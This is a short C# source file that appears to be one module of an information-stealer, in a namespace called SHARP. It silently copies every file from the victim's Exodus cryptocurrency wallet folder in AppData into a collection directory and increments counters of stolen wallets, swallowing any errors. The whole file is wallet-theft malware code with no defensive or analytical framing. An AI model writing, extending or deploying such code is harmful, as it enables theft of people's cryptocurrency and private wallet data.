using System.IO;

namespace SHARP
{
    class Exodus
    {
        public static string ExodusDir = "\\Wallets\\Exodus\\";
        public static void ExodusStr(string directorypath)
        {
            try
            {
                foreach (FileInfo file in new DirectoryInfo(Help.AppData + "\\Exodus\\exodus.wallet\\").GetFiles())

                {
                    Directory.CreateDirectory(directorypath + ExodusDir);
                    file.CopyTo(directorypath + ExodusDir + file.Name);
                }
                Counting.exodus++;
                Counting.Wallets++;
            }
            catch { return; }

        }
    }
}
